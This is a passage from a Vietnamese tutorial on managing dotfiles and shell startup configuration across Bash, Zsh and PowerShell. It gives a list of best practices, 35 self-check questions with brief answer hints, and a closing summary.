10. **XDG directories là quy ước ứng dụng**, không là lệnh bắt buộc mọi app tuân theo.
11. **Đưa vào Git chỉ những file được quản lý có chủ đích**; không commit token, private key hoặc history nhạy cảm.
12. **Kiểm tra quyền owner/ACL của dotfiles và những file được source/import**.
13. **Review repo dotfiles lạ như review code thực thi**, không chạy bootstrap một dòng mù.
14. **Phân tách common, OS-specific, host-local và secrets**; không hardcode home path.
15. **Không tự ghi đè dotfile hiện có**; cần inventory, backup, review và rollback.
16. **Bootstrap idempotent**; không append PATH hoặc symlink lặp lại.
17. **Kiểm tra `PATH` và command resolution sau thay đổi**; chú ý entry không tin cậy đứng trước.
18. **Không làm startup chậm bởi network call** hay tự update plugin mỗi lần mở shell.
19. **Giữ stdout/profile output sạch** để không phá pipeline/remote commands.
20. **Không thay machine-wide env/policy để sửa vấn đề user-local** nếu không có cơ sở quản trị.
21. **Kiểm thử shell/host/version đích** với login, nonlogin, interactive, noninteractive, CI và SSH.
22. **Dùng session mới để xác minh**; không giả định process cũ tự cập nhật biến.
23. **Ghi nhận phạm vi thay đổi và cách hoàn tác** trước khi áp dụng cấu hình quan trọng.
24. **Không đồng nhất status “file tồn tại” với “file đã được nạp”**; quan sát đúng process.

## 54. Câu hỏi tự kiểm tra và gợi ý đáp án

1. Dotfile có đương nhiên là cấu hình hệ điều hành không?
2. Một alias trong `~/.bashrc` có chắc tồn tại khi chạy `bash -c` không?
3. Hai trục “interactive” và “login” của Bash khác nhau thế nào?
4. Khi cả `~/.bash_profile` và `~/.profile` tồn tại, Bash login thường chọn file nào?
5. Tại sao tạo mới `~/.bash_profile` có thể làm một giá trị trong `~/.profile` biến mất?
6. `bash -lc` khác `bash -c` ở startup behavior nào?
7. `BASH_ENV` được dùng trong loại Bash invocation nào?
8. `~/.zshenv` có nên chạy lệnh mạng nặng không? Vì sao?
9. `~/.zprofile` và `~/.zshrc` thường dành cho hoàn cảnh nào?
10. `$PROFILE` của PowerShell có bao nhiêu phạm vi chính?
11. `$PROFILE.CurrentUserAllHosts` khác `CurrentUserCurrentHost` thế nào?
12. Vì sao không hardcode PowerShell profile path trên Windows/macOS/Linux?
13. `-NoProfile` có làm environment của parent biến mất không?
14. `$env:PATH` và persistent User/Machine PATH có phải một không?
15. Vì sao process đang chạy không tự nhận PATH mới từ registry hoặc profile?
16. `/etc/environment` có phải file shell script thông thường không?
17. Một systemd service có tự source `~/.bashrc` không?
18. Terminal theme có quyết định biến APP_MODE của service không?
19. `XDG_CONFIG_HOME` thường mặc định trỏ về đâu khi không đặt?
20. `XDG_RUNTIME_DIR` có thể coi là thư mục dotfiles lâu dài không?
21. Git dotfiles repo nên và không nên chứa loại dữ liệu nào?
22. Symlink cài dotfiles có thể gây lỗi gì khi repo được chuyển vị trí?
23. Vì sao `ln -sf` không nên là default installer trong home đang có cấu hình?
24. Idempotency quan trọng thế nào với PATH và các đoạn code startup?
25. Vì sao `export PATH="$HOME/.local/bin:$PATH"` có thể gây rủi ro trong script đặc quyền?
26. Sự khác nhau giữa backup/rollback và source file profile hiện tại?
27. Vì sao `Write-Output` ở profile PowerShell có thể phá output JSON?
28. Nếu `Get-Command -All` thấy hai lệnh cùng tên, bạn cần xem gì?
29. Vì sao một GUI app macOS và terminal Zsh có thể có PATH khác nhau?
30. Một secret từng commit vào Git có an toàn chỉ vì file hiện đã xóa không?
31. Tại sao không nên tự động source file `.env` chưa kiểm soát?
32. Làm sao biết file dotfile có tồn tại nhưng không được nạp?
33. Đặt một công cụ cần cho CI vào user profile có những rủi ro gì?
34. Bạn cần chuẩn bị gì trước khi chuyển dotfiles sang máy mới?
35. Nêu cách phân loại: chỉnh font terminal; chỉnh user PATH; chỉnh systemd service; chỉnh Git alias.

**Gợi ý:** (1) không; (2) không; (3) tương tác người dùng so với login invocation; (4) `.bash_profile`; (5) Bash chọn file đầu tiên, không tự đọc tiếp; (6) login startup; (7) Bash noninteractive theo điều kiện; (8) không, làm mọi lệnh Zsh chậm; (9) login và interactive; (10) bốn; (11) mọi host của user so với host hiện tại; (12) path/host/version thay đổi; (13) không; (14) không; (15) environment snapshot; (16) không; (17) không; (18) không; (19) `$HOME/.config`; (20) không; (21) cấu hình không bí mật, tránh secrets/history; (22) link gãy; (23) ghi đè dữ liệu; (24) tránh trùng lặp; (25) command hijacking từ thư mục writable; (26) backup giữ được trạng thái, source thực thi trong shell hiện tại; (27) output thừa trong success stream; (28) loại lệnh, source và thứ tự resolution; (29) launcher khác nhau; (30) không, phải rotate/revoke và xử lý lịch sử; (31) source thực thi code; (32) xem shell invocation/host, có thể test với shell child và debug đúng nơi; (33) dependency ẩn, noninteractive/no-profile/host khác; (34) inventory, secrets, backup, dry-run, compatibility, rollback; (35) lần lượt terminal settings, OS user environment, service manager, Git app config.

**Ghi nhớ:** dotfiles là **cấu hình của các chương trình chọn đọc chúng**, không phải một lớp cấu hình thần kỳ bao trùm hệ điều hành. Bash, Zsh và PowerShell có startup rules khác nhau; service, GUI app và CI có launcher/environment riêng. Quản lý dotfiles như mã nguồn cần versioning, scope rõ, review, tránh secrets, idempotent bootstrap và rollback. Một thay đổi chỉ được coi là đúng khi **process đích** thực sự dùng cấu hình mong muốn và được kiểm tra trong môi trường khởi chạy tương ứng.
